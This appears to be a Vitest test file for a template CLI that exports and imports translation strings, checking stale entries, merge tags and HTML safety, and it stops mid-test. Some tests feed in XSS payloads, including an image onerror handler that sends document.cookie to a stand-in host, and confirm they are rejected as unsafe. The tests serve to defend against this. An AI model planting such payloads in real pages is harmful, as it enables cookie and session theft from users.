import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { spawnSync } from "node:child_process";
import {
  applyOperations,
  createCustomBlock,
  createDefaultTemplateContent,
  createImageBlock,
  createParagraphBlock,
  createTableBlock,
  sourceHash,
  type CustomBlockDefinition,
  type LocaleString,
} from "@templatical/types";
import { parseArgs } from "../src/cli/args";
import { runStrings } from "../src/cli/commands/strings";
import { InputError, InvalidTemplateError } from "../src/cli/io";
import { setJsonMode } from "../src/cli/output";

let dir: string;
let file: string;
const bin = resolve(import.meta.dirname, "../dist/bin.js");
const run = (...args: string[]) =>
  spawnSync(process.execPath, [bin, "strings", ...args], { encoding: "utf8" });
const read = (path: string) => JSON.parse(readFileSync(path, "utf8"));
const write = (path: string, data: unknown) =>
  writeFileSync(path, JSON.stringify(data));

function fixture() {
  const content = createDefaultTemplateContent();
  content.settings.locale = "en";
  content.settings.locales = ["de"];
  content.blocks = [
    createParagraphBlock({ id: "missing", content: "Hello {{name}} Sable" }),
    createParagraphBlock({
      id: "stale",
      content: "New text",
      l10n: {
        de: {
          text: {
            content: {
              value: "Alter Text",
              sourceHash: sourceHash("Old text"),
            },
          },
        },
      },
    }),
    createParagraphBlock({
      id: "current",
      content: "Welcome",
      l10n: {
        de: {
          text: {
            content: { value: "Willkommen", sourceHash: sourceHash("Welcome") },
          },
        },
      },
    }),
    createImageBlock({
      id: "image",
      alt: "A photo",
      src: "https://x.test/photo.png",
    }),
  ];
  write(file, content);
  return content;
}

function exported(...args: string[]) {
  const result = run("export", file, "--locale", "de", ...args);
  expect(result.status, result.stderr).toBe(0);
  const body = JSON.parse(result.stdout);
  return (args.includes("--json") ? body.data : body) as {
    templatical: string;
    sourceLocale: string;
    targetLocale: string;
    strings: (LocaleString & { previous?: string })[];
  };
}

beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), "tt-strings-"));
  file = join(dir, "template.json");
  fixture();
});
afterEach(() => rmSync(dir, { recursive: true, force: true }));

describe("strings export", () => {
  it.each(["gaps", "all"])(
    "exports changed-tag stale fields under %s and imports the current tag",
    (only) => {
      const content = fixture();
      content.blocks = [
        createParagraphBlock({
          id: "copy",
          content: "Hello {{first_name}}",
          l10n: {
            de: {
              text: {
                content: {
                  value: "Hallo {{name}}",
                  sourceHash: sourceHash("Hello {{name}}"),
                },
              },
            },
          },
        }),
      ];
      write(file, content);
      const data = exported("--only", only);
      expect(data.strings).toEqual([
        {
          id: "copy/content",
          format: "html",
          source: 'Hello <x id="1"/>',
          sourceHash: sourceHash("Hello {{first_name}}"),
        },
      ]);
      data.strings[0].text = 'Hallo <x id="1"/>';
      const strings = join(dir, "strings.json");
      write(strings, data);
      const result = run("import", file, strings, "--json");
      expect(result.status, result.stderr).toBe(0);
      expect(JSON.parse(result.stdout).data).toEqual({
        applied: 1,
        rejected: [],
        skipped: [],
        file,
      });
      expect(read(file).blocks[0].l10n.de.text.content).toEqual({
        value: "Hallo {{first_name}}",
        sourceHash: sourceHash("Hello {{first_name}}"),
      });
    },
  );
  it("prints the strings/1 file, with missing and stale fields by default, even with --json", () => {
    const data = exported("--json");
    expect(Object.keys(data)).toEqual([
      "templatical",
      "sourceLocale",
      "targetLocale",
      "strings",
    ]);
    expect(data).toMatchObject({
      templatical: "strings/1",
      sourceLocale: "en",
      targetLocale: "de",
    });
    expect(data.strings.map((s) => s.id)).toEqual([
      "missing/content",
      "stale/content",
      "image/alt",
    ]);
    expect(data.strings[0]).toEqual({
      id: "missing/content",
      format: "html",
      source: 'Hello <x id="1"/> Sable',
      sourceHash: sourceHash("Hello {{name}} Sable"),
    });
    expect(data.strings[1]).toEqual({
      id: "stale/content",
      format: "html",
      source: "New text",
      sourceHash: sourceHash("New text"),
      previous: "Alter Text",
    });
  });
  it("exports a stale entry's translation as previous, without text, under --only all too", () => {
    expect(exported("--only", "all", "--block", "stale").strings).toEqual([
      {
        id: "stale/content",
        format: "html",
        source: "New text",
        sourceHash: sourceHash("New text"),
        previous: "Alter Text",
      },
    ]);
  });
  it("refuses the default language with exit 1 and no stdout", () => {
    const before = readFileSync(file, "utf8");
    const result = run("export", file, "--locale", "en", "--json");
    expect(result.status).toBe(1);
    expect(result.stderr).toBe("");
    expect(JSON.parse(result.stdout)).toMatchObject({
      ok: false,
      version: 1,
      error: {
        code: "invalid_input",
        message: expect.stringContaining(
          `"en" is the default language of ${file}, not a language version.`,
        ),
      },
    });
    expect(readFileSync(file, "utf8")).toBe(before);
  });
  it("includes current translations with --only all and filters by --block", () => {
    expect(exported("--only", "all").strings.map((s) => s.id)).toContain(
      "current/content",
    );
    expect(exported("--only", "all", "--block", "current").strings).toEqual([
      {
        id: "current/content",
        format: "html",
        source: "Welcome",
        sourceHash: sourceHash("Welcome"),
        text: "Willkommen",
      },
    ]);
  });
  it("defaults to liquid and accepts each editor syntax preset", () => {
    expect(exported().strings).toEqual(exported("--syntax", "liquid").strings);
    const content = fixture();
    for (const [syntax, tag] of [
      ["handlebars", "{{{name}}}"],
      ["mailchimp", "*|NAME|*"],
      ["ampscript", "%%=name=%%"],
    ]) {
      content.blocks = [
        createParagraphBlock({ id: "copy", content: `Hi ${tag}` }),
      ];
      write(file, content);
      expect(exported("--syntax", syntax).strings[0].source).toBe(
        'Hi <x id="1"/>',
      );
    }
  });
  it("masks protected terms and writes --out with a JSON summary", () => {
    const terms = join(dir, "terms.json");
    write(terms, [" Sable "]);
    const out = join(dir, "nested", "strings.json");
    const result = run(
      "export",
      file,
      "--locale",
      "de",
      "--do-not-translate",
      terms,
      "--out",
      out,
      "--json",
    );
    expect(result.status, result.stderr).toBe(0);
    expect(JSON.parse(result.stdout).data).toEqual({
      file: out,
      sourceLocale: "en",
      targetLocale: "de",
      count: 3,
    });
    expect(read(out).strings[0].source).toBe('Hello <x id="1"/> <x id="2"/>');
  });
  it("reports unknown_locale on stderr and exits 1 without stdout", () => {
    const result = run("export", file, "--locale", "fr", "--json");
    expect(result.status).toBe(1);
    expect(result.stderr).toBe("");
    expect(JSON.parse(result.stdout)).toMatchObject({
      ok: false,
      version: 1,
      error: {
        code: "invalid_input",
        message: expect.stringContaining("unknown_locale"),
      },
    });
  });
  it.each([
    ["--only", "some"],
    ["--syntax", "custom"],
    ["--locale"],
    ["--block"],
    ["--out"],
  ])("rejects invalid or missing option values: %s %s", (...flags) => {
    const result = run("export", file, "--locale", "de", ...flags);
    expect(result.status).toBe(2);
    expect(result.stderr).toContain(flags[0]);
    expect(result.stderr).not.toContain("Unknown command");
    expect(result.stdout).toBe("");
  });
});

describe("strings import", () => {
  it("applies nothing for a stale entry imported unchanged and never reads previous", () => {
    const data = exported();
    const strings = join(dir, "strings.json");
    write(strings, data);
    const result = run("import", file, strings, "--json");
    expect(result.status, result.stderr).toBe(0);
    expect(JSON.parse(result.stdout).data).toEqual({
      applied: 0,
      rejected: [],
      skipped: [
        { id: "missing/content", reason: "missing" },
        { id: "stale/content", reason: "stale" },
        { id: "image/alt", reason: "missing" },
      ],
      file,
    });
    expect(read(file).blocks[1].l10n.de.text.content).toEqual({
      value: "Alter Text",
      sourceHash: sourceHash("Old text"),
    });
    const stale = data.strings.find((entry) => entry.id === "stale/content")!;
    data.strings = [
      { ...stale, previous: "<script>alert(1)</script>", text: "Neuer Text" },
    ];
    write(strings, data);
    const filled = run("import", file, strings, "--json");
    expect(filled.status, filled.stderr).toBe(0);
    expect(JSON.parse(filled.stdout).data.applied).toBe(1);
    expect(read(file).blocks[1].l10n.de.text.content).toEqual({
      value: "Neuer Text",
      sourceHash: sourceHash("New text"),
    });
  });
  it("refuses a strings file exported before another language became the default, writing nothing", () => {
    const data = exported();
    for (const entry of data.strings) entry.text = entry.source;
    const strings = join(dir, "strings.json");
    write(strings, data);
    write(
      file,
      applyOperations(read(file), [{ op: "setDefaultLocale", locale: "de" }]),
    );
    const before = readFileSync(file, "utf8");
    const result = run("import", file, strings, "--json");
    expect(result.status).toBe(2);
    expect(result.stderr).toBe("");
    expect(JSON.parse(result.stdout)).toMatchObject({
      ok: false,
      version: 1,
      error: {
        code: "usage",
        message: `${strings} was exported from "en", but the default language of ${file} is "de". Export the strings again.`,
      },
    });
    expect(readFileSync(file, "utf8")).toBe(before);
  });
  it("refuses a strings file that targets the default language with exit 1, writing nothing", () => {
    const data = exported();
    data.targetLocale = "en";
    for (const entry of data.strings) entry.text = entry.source;
    const strings = join(dir, "strings.json");
    write(strings, data);
    const before = readFileSync(file, "utf8");
    const result = run("import", file, strings, "--json");
    expect(result.status).toBe(1);
    expect(result.stderr).toBe("");
    expect(JSON.parse(result.stdout)).toMatchObject({
      ok: false,
      version: 1,
      error: {
        code: "invalid_input",
        message: expect.stringContaining(
          `"en" is the default language of ${file}, not a language version.`,
        ),
      },
    });
    expect(readFileSync(file, "utf8")).toBe(before);
  });
  it("rejects markup a text-format source doesn't carry as unsafe_html", () => {
    const data = exported("--only", "all");
    data.strings = data.strings.filter((entry) => entry.id === "image/alt");
    data.strings[0].text = "<img src=x onerror=alert(1)>";
    const strings = join(dir, "strings.json");
    write(strings, data);
    const result = run("import", file, strings, "--json");
    expect(result.status).toBe(1);
    expect(JSON.parse(result.stdout).data).toEqual({
      applied: 0,
      rejected: [{ id: "image/alt", reason: "unsafe_html" }],
      skipped: [],
      file,
    });
    expect(read(file).blocks[3].l10n).toBeUndefined();
  });
  it("exports a table cell as html and imports it under the rich-text check", () => {
    const chip =
      '<span data-merge-tag="{{guest.first_name}}">First name</span>';
    const html = `Fish &amp; Chips <strong>Bold</strong> ${chip}`;
    const content = fixture();
    content.blocks = [
      createTableBlock({
        id: "t",
        rows: [{ id: "r", cells: [{ id: "c", content: html }] }],
      }),
    ];
    write(file, content);
    const data = exported();
    expect(data.strings).toEqual([
      {
        id: "t/rows.r.cells.c.content",
        format: "html",
        source: 'Fish &amp; Chips <strong>Bold</strong> <x id="1"/>',
        sourceHash: sourceHash(html),
      },
    ]);
    data.strings[0].text = 'Fisch &amp; Pommes <em>Fett</em> <x id="1"/>';
    const strings = join(dir, "strings.json");
    write(strings, data);
    const result = run("import", file, strings, "--json");
    expect(result.status, result.stderr).toBe(0);
    expect(JSON.parse(result.stdout).data).toEqual({
      applied: 1,
      rejected: [],
      skipped: [],
      file,
    });
    expect(
      read(file).blocks[0].l10n.de.text["rows.r.cells.c.content"].value,
    ).toBe(`Fisch &amp; Pommes <em>Fett</em> ${chip}`);
  });
  it.each(["sub", "sup", "mark"])(
    "round-trips a table cell that keeps <%s>",
    (tag) => {
      const html = `H<${tag}>2</${tag}>O`;
      const content = fixture();
      content.blocks = [
        createTableBlock({
          id: "t",
          rows: [{ id: "r", cells: [{ id: "c", content: html }] }],
        }),
      ];
      write(file, content);
      const data = exported();
      expect(data.strings[0].source).toBe(html);
      data.strings[0].text = `Wasser H<${tag}>2</${tag}>O`;
      const strings = join(dir, "strings.json");
      write(strings, data);
      const result = run("import", file, strings, "--json");
      expect(result.status, result.stderr).toBe(0);
      expect(JSON.parse(result.stdout).data).toEqual({
        applied: 1,
        rejected: [],
        skipped: [],
        file,
      });
      expect(
        read(file).blocks[0].l10n.de.text["rows.r.cells.c.content"].value,
      ).toBe(`Wasser H<${tag}>2</${tag}>O`);
    },
  );
  it("checks custom-block text fields from definitions against their source", () => {
    const definition: CustomBlockDefinition = {
      type: "welcome",
      name: "Welcome",
      fields: [
        {
          key: "heading",
          label: "Heading",
          type: "text",
          default: "Use <b> for bold",
        },
      ],
      template: "<p>{{ heading }}</p>",
    };
    const definitions = join(dir, "definitions.json");
    write(definitions, [definition]);
    const content = fixture();
    content.blocks = [{ ...createCustomBlock(definition), id: "welcome" }];
    write(file, content);
    const strings = join(dir, "strings.json");
    const exportedFile = run(
      "export",
      file,
      "--locale",
      "de",
      "--definitions",
      definitions,
    );
    expect(exportedFile.status, exportedFile.stderr).toBe(0);
    const data = JSON.parse(exportedFile.stdout);
    expect(data.strings.map((entry: LocaleString) => entry.id)).toEqual([
      "welcome/fieldValues.heading",
    ]);
    data.strings[0].text = "<img src=x onerror=fetch('//x/'+document.cookie)>";
    write(strings, data);
    const unsafe = run(
      "import",
      file,
      strings,
      "--definitions",
      definitions,
      "--json",
    );
    expect(unsafe.status).toBe(1);
    expect(JSON.parse(unsafe.stdout).data.rejected).toEqual([
      { id: "welcome/fieldValues.heading", reason: "unsafe_html" },
    ]);
    data.strings[0].text = "Nutzen Sie <b> für Fett";
    write(strings, data);
    const safe = run(
      "import",
      file,
      strings,
      "--definitions",
      definitions,
      "--json",
    );
    expect(safe.status, safe.stderr).toBe(0);
    expect(read(file).blocks[0].l10n.de.text["fieldValues.heading"].value).toBe(
      "Nutzen Sie <b> für Fett",
    );
  });
  it.each(["</table>", "</mj-text>", "<p>x</div>"])(
    "rejects raw closing markup %s and still applies the accepted string",
    (html) => {
      const data = exported("--only", "all");
      data.strings = data.strings.filter(
        (entry) => entry.id === "current/content" || entry.id === "image/alt",
      );
      data.strings[0].text = html;
      data.strings[1].text = "Ein Foto";
      const strings = join(dir, "strings.json");
      write(strings, data);
      const result = run("import", file, strings, "--json");
      expect(result.status).toBe(1);
      expect(JSON.parse(result.stdout).data).toEqual({
        applied: 1,
        rejected: [{ id: "current/content", reason: "unsafe_html" }],
        skipped: [],
        file,
      });
      expect(read(file).blocks[2].l10n.de.text.content.value).toBe(
        "Willkommen",
      );
      expect(read(file).blocks[3].l10n.de.text.alt.value).toBe("Ein Foto");
    },
  );
  it("reports an emptied default as stale", () => {
    const data = exported("--only", "all", "--block", "current");
    const content = fixture();
    content.blocks[2] = createParagraphBlock({
      ...content.blocks[2],
      content: "",
    });
    write(file, content);
    const strings = join(dir, "strings.json");
    write(strings, data);
    const result = run("import", file, strings, "--json");
    expect(result.status).toBe(1);
    expect(JSON.parse(result.stdout).data.rejected).toEqual([
      { id: "current/content", reason: "stale" },
    ]);
    expect(
      JSON.parse(readFileSync(file, "utf8")).blocks[2].l10n.de.text.content
        .value,
    ).toBe("Willkommen");
  });
  it("reports stale when an edited default also changes its tags", () => {
    const content = fixture();
    content.blocks = [
      createParagraphBlock({
        id: "copy",
        content: "Hi {{name}}",
        l10n: {
          de: {
            text: {
              content: {
                value: "Hallo {{name}}",
                sourceHash: sourceHash("Hi {{name}}"),
              },
            },
          },
        },
      }),
    ];
    write(file, content);
    const data = exported("--only", "all");
    content.blocks[0] = createParagraphBlock({
      ...content.blocks[0],
      content: "Hi {{first_name}}",
    });
    write(file, content);
    const strings = join(dir, "strings.json");
    write(strings, data);
    const result = run("import", file, strings, "--json");
    expect(result.status).toBe(1);
    expect(JSON.parse(result.stdout).data.rejected).toEqual([
      { id: "copy/content", reason: "stale" },
    ]);
  });
  it.each([
    "out",
    "block",
    "only",
    "syntax",
    "definitions",
    "do-not-translate",
  ])("does not consume --json as a missing --%s value", (flag) => {
    const result = run(
      "export",
      file,
      "--locale",
      "de",
      `--${flag}`,
      "--json",
      "--cwd",
      dir,
    );
    expect(result.status).toBe(2);
    expect(result.stderr).toBe("");
    const body = JSON.parse(result.stdout);
    expect(body).toMatchObject({
      ok: false,
      version: 1,
      error: { code: "usage" },
    });
    expect(body.error.message).toContain(`--${flag}`);
    expect(body.error.message).toMatch(/needs/);
  });
  it("applies every value and stores its sourceHash", () => {
    const data = exported();
    for (const s of data.strings)
      s.text = s.source
        .replace("Hello", "Hallo")
        .replace("New text", "Neuer Text")
        .replace("A photo", "Ein Foto");
    const strings = join(dir, "strings.json");
    write(strings, data);
    const result = run("import", file, strings, "--json");
    expect(result.status, result.stderr).toBe(0);
    expect(JSON.parse(result.stdout).data).toEqual({
      applied: 3,
      rejected: [],
      skipped: [],
      file,
    });
    expect(read(file).blocks[0].l10n.de.text.content).toEqual({
      value: "Hallo {{name}} Sable",
      sourceHash: sourceHash("Hello {{name}} Sable"),
    });
    expect(read(file).blocks[3].l10n.de.text.alt.value).toBe("Ein Foto");
  });
  it("reports every rejection reason and still writes accepted strings", () => {
    const data = exported("--only", "all");
    data.strings = [
      { ...data.strings[0], text: "Hallo" },
      { ...data.strings[1], sourceHash: "00000000", text: "Alt" },
      { ...data.strings[2], text: "<script>alert(1)</script>" },
      { ...data.strings[3], text: "Ein Foto" },
      {
        id: "image/src",
        format: "text",
        source: "https://x.test/photo.png",
        sourceHash: sourceHash("https://x.test/photo.png"),
        text: "https://x.test/de.png",
      },
      {
        id: "deleted/content",
        format: "html",
        source: "Gone",
        sourceHash: sourceHash("Gone"),
        text: "Weg",
      },
    ];
    const strings = join(dir, "strings.json");
    write(strings, data);
    const result = run("import", file, strings, "--json");
    expect(result.status).toBe(1);
    expect(JSON.parse(result.stdout).data).toEqual({
      applied: 1,
      rejected: [
        { id: "missing/content", reason: "tags_changed" },
        { id: "stale/content", reason: "stale" },
        { id: "current/content", reason: "unsafe_html" },
        { id: "image/src", reason: "not_translatable" },
        { id: "deleted/content", reason: "unknown_field" },
      ],
      skipped: [],
      file,
    });
    expect(read(file).blocks[3].l10n.de.text.alt.value).toBe("Ein Foto");
    expect(read(file).blocks[0].l10n).toBeUndefined();
    expect(read(file).blocks[2].l10n.de.text.content.value).toBe("Willkommen");
  });
  it("rejects a default edited after export as stale, leaving its translation intact", () => {
    const data = exported("--only", "all", "--block", "current");
    data.strings[0].text = "Neu";
    const content = fixture();
    content.blocks[2] = createParagraphBlock({
      ...content.blocks[2],
      content: "Welcome back",
    });
    write(file, content);
    const strings = join(dir, "strings.json");
    write(strings, data);
    const result = run("import", file, strings, "--json");
    expect(result.status).toBe(1);
    expect(JSON.parse(result.stdout).data.rejected).toEqual([
      { id: "current/content", reason: "stale" },
    ]);
    expect(read(file).blocks[2].l10n.de.text.content.value).toBe("Willkommen");
  });
  it("unmasks merge chips, attribute tags and protected terms before checking rich-text safety; --out preserves the input", () => {
    const chip = '<span data-merge-tag="{{name}}">Name</span>';
    const logic = '<span data-logic-merge-tag="{% endif %}">ENDIF</span>';
    const content = fixture();
    content.blocks = [
      createParagraphBlock({
        id: "copy",
        content: `<p>Sable ${chip} <a href="{{url}}">Go</a>${logic}</p>`,
      }),
    ];
    write(file, content);
    const before = readFileSync(file, "utf8");
    const terms = join(dir, "terms.json");
    write(terms, ["Sable"]);
    const data = exported("--do-not-translate", terms);
    expect(data.strings[0].source).toBe(
      '<p><x id="1"/> <x id="2"/> <a href="__x3__">Go</a><x id="4"/></p>',
    );
    data.strings[0].text = data.strings[0].source.replace("Go", "Los");
    const strings = join(dir, "strings.json");
    write(strings, data);
    const out = join(dir, "out.json");
    const result = run(
      "import",
      file,
      strings,
      "--do-not-translate",
      terms,
      "--out",
      out,
      "--json",
    );
    expect(result.status, result.stderr).toBe(0);
    expect(JSON.parse(result.stdout).data).toEqual({
      applied: 1,
      rejected: [],
      skipped: [],
      file: out,
    });
    expect(read(out).blocks[0].l10n.de.text.content.value).toBe(
      `<p>Sable ${chip} <a href="{{url}}">Los</a>${logic}</p>`,
    );
    expect(readFileSync(file, "utf8")).toBe(before);
  });
  it("checks placeholders before unsafe HTML and rejects unsafe restored tokens", () => {
    const content = fixture();
    content.blocks = [
      createParagraphBlock({
        id: "copy",
        content: '<span data-merge-tag="{{name}}" onclick="bad()">Name</span>',
      }),
    ];
    write(file, content);
    const data = exported();
    const strings = join(dir, "strings.json");
    data.strings[0].text = "<script>bad()</script>";
    write(strings, data);
    expect(
      JSON.parse(run("import", file, strings, "--json").stdout).data.rejected,
    ).toEqual([{ id: "copy/content", reason: "tags_changed" }]);
    data.strings[0].text = data.strings[0].source;
    write(strings, data);
    const result = run("import", file, strings, "--json");
    expect(result.status).toBe(1);
    expect(JSON.parse(result.stdout).data.rejected).toEqual([
      { id: "copy/content", reason: "unsafe_html" },
    ]);
  });
  it.each(
    [
      null,
      [],
      {},
      {
        templatical: "strings/2",
        sourceLocale: "en",
        targetLocale: "de",
        strings: [],
      },
      {
        templatical: "strings/1",
        sourceLocale: "en",
        targetLocale: "de",
        strings: [{ id: "copy/content", text: 4 }],
      },
    ].map((data, index) => ({ data, index })),
  )("rejects malformed strings file $index", ({ data }) => {
    const strings = join(dir, "strings.json");
    write(strings, data);
    const before = readFileSync(file, "utf8");
    const result = run("import", file, strings, "--json");
    expect(result.status).toBe(1);
    expect(result.stderr).toBe("");
    expect(JSON.parse(result.stdout)).toMatchObject({
      ok: false,
      version: 1,
      error: {
        code: "invalid_input",
        message: expect.stringContaining("strings/1"),
      },
    });
    expect(readFileSync(file, "utf8")).toBe(before);
  });
  it("reports unreadable or non-JSON strings files and missing arguments as misuse", () => {
    const strings = join(dir, "strings.json");
    const missing = run("import", file, strings);
    expect(missing.status).toBe(1);
    expect(missing.stderr).toContain(`Could not read ${strings}`);
    expect(missing.stdout).toBe("");
    writeFileSync(strings, "{");
    const invalid = run("import", file, strings);
    expect(invalid.status).toBe(1);
    expect(invalid.stderr).toContain("not valid JSON");
    expect(invalid.stdout).toBe("");
    const argument = run("import", file);
    expect(argument.status).toBe(2);
    expect(argument.stderr).toContain("strings import needs");
  });
  it.each(
    [
      null,
      "Sable",
      [""],
      ["  "],
      [1],
      ["a".repeat(101)],
      Array(501).fill("a"),
    ].map((data, index) => ({ data, index })),
  )("rejects invalid do-not-translate file $index", ({ data }) => {
    const terms = join(dir, "terms.json");
    write(terms, data);
    const result = run(
      "export",
      file,
      "--locale",
      "de",
      "--do-not-translate",
      terms,
    );
    expect(result.status).toBe(1);
    expect(result.stdout).toBe("");
    expect(result.stderr).toContain(
      "--do-not-translate must be an array of at most 500 terms, each 1–100 characters.",
    );
  });
});

describe("strings import diagnostics", () => {
  it("explains an unspaced less-than comparison without changing the JSON rejection", () => {
    const data = exported("--only", "all");
    data.strings = data.strings.filter((entry) => entry.id === "image/alt");
    data.strings[0].text = "a<b";
    const strings = join(dir, "strings.json");
    write(strings, data);
    const human = run("import", file, strings);
    expect(human.status).toBe(1);
    expect(human.stdout).toContain("image/alt: unsafe_html");
    expect(human.stdout).toContain(
      '  - image/alt: unsafe_html\n    A "<" directly before a letter reads as markup. Write "a < b" with a space.',
    );
    const json = run("import", file, strings, "--json");
    expect(json.status).toBe(1);
    expect(JSON.parse(json.stdout).data.rejected).toEqual([
      { id: "image/alt", reason: "unsafe_html" },
    ]);
    expect(json.stdout).not.toContain("reads as markup");
    expect(read(file).blocks[3].l10n).toBeUndefined();
    data.strings[0].text = "a < b";
    write(strings, data);
    const spaced = run("import", file, strings);
    expect(spaced.status, spaced.stderr).toBe(0);
    expect(spaced.stdout).not.toContain("reads as markup");
    expect(read(file).blocks[3].l10n.de.text.alt.value).toBe("a < b");
  });

  it.each([
    ["an html attribute", "current", '<span onclick="bad()">Hallo</span>'],
    ["an html tag the default lacks", "current", "<table>Hallo</table>"],
    ["a text comment", "image", "Foto <!-- x -->"],
    ["a text closing tag", "image", "Foto </b>"],
  ])("gives no comparison hint for %s", (_name, block, text) => {
    const data = exported("--only", "all", "--block", block);
    data.strings[0].text = text;
    const strings = join(dir, "strings.json");
    write(strings, data);
    const result = run("import", file, strings);
    expect(result.status).toBe(1);
    expect(result.stdout).toContain(": unsafe_html");
    expect(result.stdout).not.toContain("reads as markup");
  });

  it("lists every entry without text as skipped: stale for an out-of-date field, missing otherwise", () => {
    const data = exported();
    expect(data.strings.map((entry) => entry.id)).toEqual([
      "missing/content",
      "stale/content",
      "image/alt",
    ]);
    const strings = join(dir, "strings.json");
    write(strings, data);
    // The defaults change again after the export: the entries are out of date,
    // but each field is still classified by its stored translation.
    const content = fixture();
    content.blocks[1] = createParagraphBlock({
      ...content.blocks[1],
      content: "Newer text",
    });
    content.blocks[3] = createImageBlock({
      ...content.blocks[3],
      alt: "A different photo",
    });
    write(file, content);
    const result = run("import", file, strings, "--json");
    expect(result.status, result.stderr).toBe(0);
    expect(JSON.parse(result.stdout).data).toEqual({
      applied: 0,
      rejected: [],
      skipped: [
        { id: "missing/content", reason: "missing" },
        { id: "stale/content", reason: "stale" },
        { id: "image/alt", reason: "missing" },
      ],
      file,
    });
    const human = run("import", file, strings);
    expect(human.status, human.stderr).toBe(0);
    expect(human.stdout).toBe(
      [
        `Applied 0 strings to ${file}`,
        "  Skipped missing/content: missing",
        "  Skipped stale/content: stale",
        "  Skipped image/alt: missing",
        "",
      ].join("\n"),
    );
    expect(read(file).blocks[0].l10n).toBeUndefined();
    expect(read(file).blocks[1].l10n.de.text.content.value).toBe("Alter Text");
    expect(read(file).blocks[3].l10n).toBeUndefined();
  });

  it("does not list an entry with text as skipped", () => {
    const data = exported();
    data.strings[0].text = 'Hallo <x id="1"/> Sable';
    const strings = join(dir, "strings.json");
    write(strings, data);
    const result = run("import", file, strings, "--json");
    expect(result.status, result.stderr).toBe(0);
    expect(JSON.parse(result.stdout).data).toEqual({
      applied: 1,
      rejected: [],
      skipped: [
        { id: "stale/content", reason: "stale" },
        { id: "image/alt", reason: "missing" },
      ],
      file,
    });
  });
});

describe("strings import inline styles", () => {
  it("rejects a translated list when the default is a paragraph", () => {
    const content = fixture();
    content.blocks = [
      createParagraphBlock({ id: "copy", content: "<p>Hello</p>" }),
    ];
    write(file, content);
    const data = exported();
    data.strings[0].text = "<ul><li>Hallo</li></ul>";
    const strings = join(dir, "strings.json");
    write(strings, data);
    const result = run("import", file, strings, "--json");
    expect(result.status).toBe(1);
    expect(JSON.parse(result.stdout).data).toEqual({
      applied: 0,
      rejected: [{ id: "copy/content", reason: "unsafe_html" }],
      skipped: [],
      file,
    });
    expect(read(file).blocks[0].l10n).toBeUndefined();
  });

  it.each([
    ["unordered", "<ul><li>Hello</li></ul>", "<ul><li>Hallo</li></ul>"],
    ["ordered", "<ol><li>Hello</li></ol>", "<ol><li>Hallo</li></ol>"],
  ])(
    "round-trips an existing %s list when only its words change",
    (_kind, source, translated) => {
      const content = fixture();
      content.blocks = [
        createParagraphBlock({
          id: "copy",
          content: source,
        }),
      ];
      write(file, content);
      const data = exported();
      expect(data.strings[0].source).toBe(source);
      data.strings[0].text = translated;
      const strings = join(dir, "strings.json");
      write(strings, data);
      const result = run("import", file, strings, "--json");
      expect(result.status, result.stderr).toBe(0);
      expect(JSON.parse(result.stdout).data).toEqual({
        applied: 1,
        rejected: [],
        skipped: [],
        file,
      });
      expect(read(file).blocks[0].l10n.de.text.content.value).toBe(translated);
    },
  );

  it.each([
    ["<p>Hello</p>", '<p style="color:red">Hallo</p>', false],
    [
      '<p style="color:red">Hello</p>',
      '<p style="color:blue">Hallo</p>',
      false,
    ],
    ['<p style="color:red">Hello</p>', '<p style="color:red">Hallo</p>', true],
    ['<p style="color:red">Hello</p>', "<p>Hallo</p>", true],
    ["<p>Hello</p>", "<p>Hallo</p>", true],
  ])(
    "checks styles against the default: %s -> %s",
    (source, text, accepted) => {
      const content = fixture();
      content.blocks = [createParagraphBlock({ id: "copy", content: source })];
      write(file, content);
      const data = exported();
      data.strings[0].text = text;
      const strings = join(dir, "strings.json");
      write(strings, data);
      const result = run("import", file, strings, "--json");
      expect(result.status, result.stderr).toBe(accepted ? 0 : 1);
      expect(JSON.parse(result.stdout).data).toEqual({
        applied: accepted ? 1 : 0,
        rejected: accepted
          ? []
          : [{ id: "copy/content", reason: "unsafe_html" }],
        skipped: [],
        file,
      });
      expect(read(file).blocks[0].l10n?.de.text.content.value).toBe(
        accepted ? text : undefined,
      );
    },
  );

  it.each([
    [
      "keeps a style that holds a merge tag",
      '<p style="font-family:__x1__">Hallo</p>',
      true,
    ],
    [
      "adds a declaration beside a merge tag",
      '<p style="font-family:__x1__;color:red">Hallo</p>',
      false,
    ],
  ])(
    "compares the restored style when a translation %s",
    (_name, text, accepted) => {
      const content = fixture();
      content.blocks = [
        createParagraphBlock({
          id: "copy",
          content: '<p style="font-family:{{font}}">Hello</p>',
        }),
      ];
      write(file, content);
      const data = exported();
      expect(data.strings[0].source).toBe(
        '<p style="font-family:__x1__">Hello</p>',
      );
      data.strings[0].text = text;
      const strings = join(dir, "strings.json");
      write(strings, data);
      const result = run("import", file, strings, "--json");
      expect(result.status, result.stderr).toBe(accepted ? 0 : 1);
      expect(JSON.parse(result.stdout).data.rejected).toEqual(
        accepted ? [] : [{ id: "copy/content", reason: "unsafe_html" }],
      );
      expect(read(file).blocks[0].l10n?.de.text.content.value).toBe(
        accepted ? '<p style="font-family:{{font}}">Hallo</p>' : undefined,
      );
    },
  );
});

// The tests above run the built binary, which coverage can't see; this one
// runs the import in the test process.
describe("strings import in process", () => {
  let stdout: string[];
  beforeEach(() => {
    stdout = [];
    vi.spyOn(process.stdout, "write").mockImplementation((chunk) => {
      stdout.push(String(chunk));
      return true;
    });
  });
  afterEach(() => {
    setJsonMode(false);
    vi.restoreAllMocks();
  });

  it("lists rejections with the less-than hint, then entries without text as skipped", () => {
    const data = exported("--only", "all");
    expect(data.strings.map((entry) => entry.id)).toEqual([
      "missing/content",
      "stale/content",
      "current/content",
      "image/alt",
    ]);
    data.strings[2].text = "<table>Willkommen</table>";
    data.strings[3].text = "a<b";
    const strings = join(dir, "strings.json");
    write(strings, data);
    expect(runStrings(parseArgs(["strings", "import", file, strings]))).toBe(1);
    expect(stdout.join("")).toBe(
      [
        `Applied 0 strings to ${file}`,
        "  - current/content: unsafe_html",
        "  - image/alt: unsafe_html",
        '    A "<" directly before a letter reads as markup. Write "a < b" with a space.',
        "  Skipped missing/content: missing",
        "  Skipped stale/content: stale",
        "",
      ].join("\n"),
    );
    expect(read(file).blocks[2].l10n.de.text.content.value).toBe("Willkommen");
    expect(read(file).blocks[3].l10n).toBeUndefined();
  });

  it("keeps a translation when a copy of the field without text follows it", () => {
    const data = exported();
    const entry = data.strings.find((s) => s.id === "missing/content")!;
    const tag = '<x id="1"/>';
